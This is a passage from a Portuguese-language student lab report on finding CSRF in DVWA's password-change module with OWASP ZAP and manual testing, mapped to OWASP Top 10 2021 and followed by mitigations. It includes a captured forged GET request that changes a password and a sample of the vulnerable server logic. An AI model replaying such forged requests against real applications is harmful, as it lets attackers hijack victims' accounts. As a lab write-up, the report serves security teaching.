as regras habilitadas e a forma como o crawler ou scanner acessa a aplicação.

% ------------------------------------------------------------
% VERBOSE DO ALERTA
% ------------------------------------------------------------

#### Interpretação do Alerta

A informação:

```bash
Absence of Anti-CSRF Tokens
```
indica que a ferramenta não identificou, na requisição analisada, um parâmetro
reconhecido como mecanismo anti-CSRF.

Um alerta dessa natureza deve ser interpretado juntamente com o contexto da
funcionalidade.

Apenas a ausência do token não é suficiente para confirmar, isoladamente, uma
exploração de CSRF.

Para confirmar a vulnerabilidade, é necessário verificar:

    
- se a funcionalidade modifica estado;
    
- se a vítima precisa estar autenticada;
    
- se o navegador envia automaticamente algum mecanismo de autenticação;
    
- se a requisição pode ser construída externamente;
    
- se não existe validação equivalente suficiente;
    
- se a ação é efetivamente executada.

No laboratório, a análise manual complementou o resultado automatizado ao
demonstrar que a ausência do token estava associada a uma operação sensível capaz
de ser reproduzida externamente.

% ------------------------------------------------------------
% REQUISIÇÃO NO HISTORY
% ------------------------------------------------------------

#### Evidência no Histórico do ZAP

O histórico HTTP do ZAP pode apresentar uma requisição semelhante a:

```bash
GET /dvwa/vulnerabilities/csrf/
?password_new=TesteCSRF123
&password_conf=TesteCSRF123
&Change=Change HTTP/1.1

Host: [ENDERECO_DVWA]
Cookie: PHPSESSID=[SESSAO]; security=low
User-Agent: Mozilla/5.0
Accept: text/html
Referer: http://[ENDERECO_DVWA]/dvwa/vulnerabilities/csrf/
Connection: keep-alive
```
Durante a análise, não foi observado um parâmetro do tipo:

```bash
csrf_token=[VALOR_ALEATORIO]
```
associado à operação sensível.

O resultado automatizado foi, portanto, correlacionado à evidência obtida
manualmente.

% ------------------------------------------------------------
% CORRELAÇÃO
% ------------------------------------------------------------

#### Correlação entre Teste Manual e OWASP ZAP

table[H]
\centering
Correlação entre análise manual e OWASP ZAP
tabular|p4cm|p4.5cm|p4.5cm|
\hline

**Característica** &
**Teste manual** &
**OWASP ZAP** 
 \hline

Funcionalidade &
Alteração de senha &
Alteração de senha 
 \hline

Token anti-CSRF &
Ausente &
Não identificado 
 \hline

Validação &
Requisição forjada executada &
Alerta automatizado relacionado à ausência de token 
 \hline

Evidência &
Alteração efetiva da senha &
Requisição sem token reconhecido 
 \hline

Conclusão &
Comportamento compatível com CSRF &
Resultado complementar ao teste manual 
 \hline

tabular
table

% ============================================================
% owasp_csrf.txt
% ============================================================

owasp\_csrf.txt

#### Correlação com OWASP Top 10 -- 2021

Na edição de 2013 do OWASP Top 10, Cross-Site Request Forgery aparecia como uma
categoria própria.

Entretanto, no **OWASP Top 10 -- 2021**, CSRF não possui uma categoria
individual.

O comportamento pode ser relacionado principalmente a falhas de projeto e de
implementação dos mecanismos de proteção da aplicação, sendo particularmente
compatível com:

center

    0.80\textwidth
        \centering
        **A04:2021 -- Insecure Design**
    

center

Essa categoria contempla situações nas quais controles necessários para impedir
cenários de abuso não foram adequadamente projetados ou implementados.

No cenário analisado, a aplicação permite uma alteração de credencial sem exigir
um valor imprevisível associado à sessão e destinado especificamente a comprovar
a legitimidade da solicitação.

% ------------------------------------------------------------
% IMPORTANTE SOBRE A CORRELAÇÃO
% ------------------------------------------------------------

#### Interpretação da Classificação

É importante destacar que a correlação de CSRF com o OWASP Top 10 -- 2021 não é
tão direta quanto ocorre com SQL Injection e XSS em **A03:2021 -- Injection**.

O CSRF deixou de ser apresentado como categoria independente no Top 10 de 2021.

Dessa forma, no presente relatório, o achado foi associado a
**A04:2021 -- Insecure Design** devido à ausência de um controle adequado
contra requisições forjadas em uma funcionalidade sensível.

A falha observada pode ser representada como:

center
**Operação sensível**
$\longrightarrow$
**Sessão autenticada**
$\longrightarrow$
**Ausência de validação anti-CSRF**
$\longrightarrow$
**Requisição externa aceita**
center

% ------------------------------------------------------------
% CAUSA
% ------------------------------------------------------------

#### Causa Técnica

A causa principal observada no laboratório foi a confiança excessiva na existência
da sessão autenticada como requisito suficiente para autorizar a alteração de
estado.

Em uma implementação vulnerável, o servidor pode realizar lógica semelhante a:

```bash
if (user_is_authenticated()) 

    $new_password = $_GET['password_new'];
    $confirm      = $_GET['password_conf'];

    if ($new_password == $confirm) 
        change_password($new_password);
    

```
Nesse exemplo, a aplicação confirma apenas:

    
- existência da sessão;
    
- igualdade entre nova senha e confirmação.

Entretanto, não existe uma validação equivalente a:

```bash
if (!valid_csrf_token($_POST['csrf_token'])) 
    reject_request();

```
Dessa forma, não há garantia suficiente de que a solicitação tenha sido iniciada
pela interface legítima da aplicação.

% ------------------------------------------------------------
% PROTEÇÃO
% ------------------------------------------------------------

#### Recomendações de Correção

A principal recomendação é a utilização de tokens anti-CSRF imprevisíveis,
associados à sessão do usuário.

Um formulário protegido poderia conter:

```bash
<form method="POST" action="/change-password">

    <input type="hidden"
           name="csrf_token"
           value="[TOKEN_ALEATORIO_DA_SESSAO]">

    <input type="password"
           name="password_new">

    <input type="password"
           name="password_conf">

    <button type="submit">
        Alterar senha
    </button>

</form>
```
No servidor, esse valor deve ser validado antes da execução da operação:

```bash
if (!hash_equals(
        $_SESSION['csrf_token'],
        $_POST['csrf_token']
    )) 

    http_response_code(403);
    exit;

```
Caso o token seja ausente ou inválido, a aplicação deve rejeitar a solicitação.

% ------------------------------------------------------------
% TOKEN
% ------------------------------------------------------------

#### Características Esperadas de um Token Anti-CSRF

Um token adequado deve possuir características como:

    
- imprevisibilidade;
    
- associação à sessão autenticada;
    
- geração por fonte criptograficamente segura;
    
- validação no lado servidor;
    
- ausência de dependência de dados controláveis pelo atacante;
    
- transmissão por meio de canal protegido.

Um exemplo conceitual de geração seria:

```bash
$_SESSION['csrf_token'] =
    bin2hex(random_bytes(32));
```
A validação deve ocorrer antes de qualquer alteração de estado.

% ------------------------------------------------------------
% MÉTODO HTTP
% ------------------------------------------------------------

#### Uso Adequado dos Métodos HTTP

Outro problema observado no cenário vulnerável é a utilização de:

```bash
GET
```
para uma operação que modifica a senha do usuário.

Requisições GET devem ser utilizadas prioritariamente para recuperação
de recursos e não para ações que alterem estado.

Uma implementação mais apropriada utilizaria:

```bash
POST /change-password HTTP/1.1
```
Entretanto, a simples substituição de GET por POST não corrige
uma vulnerabilidade CSRF.

Por exemplo:

```bash
POST /change-password HTTP/1.1
Host: exemplo.local
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

password_new=NovaSenha&
password_conf=NovaSenha
```
continua potencialmente vulnerável caso nenhum mecanismo anti-CSRF seja exigido.

% ------------------------------------------------------------
% SAMESITE
% ------------------------------------------------------------

#### Cookies SameSite

Outra camada de defesa consiste na utilização do atributo:

```bash
SameSite
```
em cookies de sessão.

Exemplos:

```bash
Set-Cookie: session=abc123; SameSite=Lax
```
ou:

```bash
Set-Cookie: session=abc123; SameSite=Strict
```
A configuração SameSite pode restringir o envio de cookies em determinados
contextos entre sites.

Entretanto, recomenda-se utilizá-la como mecanismo de defesa em profundidade,
e não como substituto universal de tokens anti-CSRF.

% ------------------------------------------------------------
% DEFESAS COMPLEMENTARES
% ------------------------------------------------------------

#### Defesas Complementares

Além do token anti-CSRF, recomenda-se:

    
- utilizar POST para operações que alterem estado;
    
- configurar adequadamente cookies com SameSite;
    
- verificar cabeçalhos Origin quando aplicável;
    
- verificar Referer como mecanismo complementar;
    
- exigir reautenticação em operações altamente sensíveis;
    
- solicitar a senha atual durante alterações críticas de credencial;
    
- utilizar frameworks que forneçam proteção CSRF nativa;
    
- evitar operações sensíveis acionáveis por simples acesso a URLs.

% ------------------------------------------------------------
% TABELA CLASSIFICAÇÃO
% ------------------------------------------------------------

#### Classificação Final

table[H]
\centering
Correlação da vulnerabilidade CSRF com OWASP Top 10
tab:owasp-csrf
tabular|p4cm|p9cm|
\hline

**Característica** & **Classificação** 
 \hline

Vulnerabilidade &
Cross-Site Request Forgery (CSRF) 
 \hline

Funcionalidade afetada &
Alteração da senha do usuário autenticado 
 \hline

Mecanismo ausente &
Token anti-CSRF adequado 
 \hline

Método HTTP observado &
GET no cenário vulnerável do laboratório 
 \hline

Validação manual &
Requisição forjada capaz de reproduzir a operação sensível 
 \hline

Validação automatizada &
Correlação com alerta do OWASP ZAP relacionado à ausência de proteção anti-CSRF

 \hline

OWASP Top 10 -- 2021 &
A04:2021 -- Insecure Design 
 \hline

Aplicação &
Damn Vulnerable Web Application (DVWA) 
 \hline

Ambiente &
Laboratório controlado e autorizado 
 \hline

tabular
table

% ============================================================
% flag_atividade4.txt
% ============================================================

flag\_atividade4.txt

Após a identificação da funcionalidade sensível, análise dos mecanismos de
proteção, reprodução manual da requisição, validação complementar por meio do ZAP
e correlação com o OWASP Top 10, foi registrada a flag exigida pela atividade.

center

    0.88\textwidth
        \centering
        Vulnerabilidade CSRF identificada e documentada
    

center

% ============================================================
% SÍNTESE
% ============================================================

### Síntese dos Resultados da Atividade 4

A atividade permitiu demonstrar o funcionamento de uma vulnerabilidade de
Cross-Site Request Forgery em uma funcionalidade autenticada capaz de alterar o
estado da aplicação.

No módulo analisado do DVWA, a alteração de senha foi utilizada como operação
sensível.

A requisição dependia da existência de uma sessão autenticada, porém, no cenário
vulnerável avaliado, não exigia um token anti-CSRF associado à sessão para
comprovar que a solicitação havia sido originada de uma interface legítima.

Essa condição permitiu construir uma requisição equivalente externamente e
demonstrar o fluxo característico de CSRF:

center
**Sessão válida**
$\longrightarrow$
**Requisição externa**
$\longrightarrow$
**Autenticação automática pelo cookie**
$\longrightarrow$
**Operação executada**
center

Os resultados podem ser sintetizados conforme a
Tabela tab:sintese-csrf.

table[H]
\centering
Síntese dos resultados da análise de CSRF
tab:sintese-csrf
tabular|p4cm|p9cm|
\hline

**Etapa** & **Resultado** 
 \hline

Funcionalidade identificada &
Alteração da senha do usuário autenticado. 
 \hline

Parâmetros principais &
password\_new, password\_conf e Change. 
 \hline

Proteção analisada &
Ausência de token anti-CSRF no cenário vulnerável. 
 \hline

Teste manual &
Construção de requisição externa reproduzindo a operação sensível. 
 \hline

Prova de conceito &
Documento HTML contendo parâmetros controlados e requisição para o endpoint
vulnerável. 
 \hline

Evidência &
Processamento da operação utilizando a sessão autenticada existente. 
 \hline

Validação ZAP &
Correlação com alerta relacionado à ausência de token anti-CSRF. 
 \hline

OWASP Top 10 -- 2021 &
A04:2021 -- Insecure Design. 
 \hline

Principal mitigação &
Token anti-CSRF validado no servidor, associado a controles complementares.

 \hline

tabular
table

A análise demonstrou também que uma ferramenta automatizada não deve ser utilizada
isoladamente para confirmar CSRF. O alerta produzido pelo scanner indica uma
condição potencialmente insegura, mas a confirmação exige compreender a
funcionalidade, o mecanismo de autenticação e a possibilidade real de reproduzir
a operação a partir de outro contexto.

A execução manual permitiu demonstrar essa relação ao reproduzir a requisição
sensível em uma prova de conceito controlada, enquanto o OWASP ZAP forneceu uma
evidência automatizada complementar.

Por fim, concluiu-se que a prevenção adequada de CSRF depende da validação da
legitimidade de cada requisição capaz de alterar estado. Para isso, destacam-se
tokens anti-CSRF imprevisíveis, métodos HTTP adequados, cookies com configuração
SameSite, validação de origem e mecanismos adicionais de confirmação para
operações críticas.

## Conclusão (Resumo Final)

O trabalho permitiu aplicar, em ambiente controlado utilizando o **DVWA**,
diferentes técnicas de análise de segurança em aplicações web. Foram realizadas
varreduras automatizadas com o **OWASP ZAP** e testes práticos envolvendo
**Cross-Site Scripting (XSS)**, **SQL Injection** e
**Cross-Site Request Forgery (CSRF)**, utilizando também ferramentas como
**Burp Suite** e **sqlmap** para validação dos resultados.

As atividades demonstraram a importância de combinar ferramentas automatizadas
com testes manuais, permitindo confirmar vulnerabilidades, analisar evidências e
identificar possíveis falsos positivos. Por fim, a correlação dos achados com o
**OWASP Top 10 -- 2021** possibilitou relacionar os testes realizados às
principais categorias de riscos de segurança em aplicações web.
